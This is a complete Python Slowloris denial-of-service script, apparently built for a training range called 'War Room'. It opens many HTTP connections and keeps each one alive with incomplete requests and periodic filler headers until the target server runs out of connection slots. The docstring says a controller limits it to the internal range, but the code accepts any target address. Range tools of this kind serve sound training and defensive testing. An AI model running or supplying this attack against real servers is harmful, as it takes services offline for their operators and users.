"""Slowloris (slow HTTP DoS) for the War Room range: open many connections and keep each one alive by
sending one more header line every few seconds, never finishing the request.

    python3 slowloris.py <target-ip> [port] [sockets] [seconds]

Runs only inside the --internal range network (the controller refuses any other target).
"""
import random
import socket
import sys
import time

host = sys.argv[1]
port = int(sys.argv[2]) if len(sys.argv) > 2 else 80
n = int(sys.argv[3]) if len(sys.argv) > 3 else 150
seconds = float(sys.argv[4]) if len(sys.argv) > 4 else 60


def opened():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(4)
    s.connect((host, port))
    s.send(f"GET /?{random.randint(0, 9999)} HTTP/1.1\r\nHost: {host}\r\n".encode())
    s.send(b"User-Agent: Mozilla/5.0\r\nAccept-language: en-US,en\r\n")
    return s


socks = []
for _ in range(n):
    try:
        socks.append(opened())
    except OSError:
        break
print(f"slowloris: {len(socks)} connections held open to {host}:{port}", flush=True)
end = time.time() + seconds
while time.time() < end:
    for s in list(socks):
        try:
            s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode())
        except OSError:
            socks.remove(s)
    while len(socks) < n:
        try:
            socks.append(opened())
        except OSError:
            break
    print(f"slowloris: keeping {len(socks)} connections alive", flush=True)
    time.sleep(5)
for s in socks:
    s.close()
print("slowloris: done", flush=True)
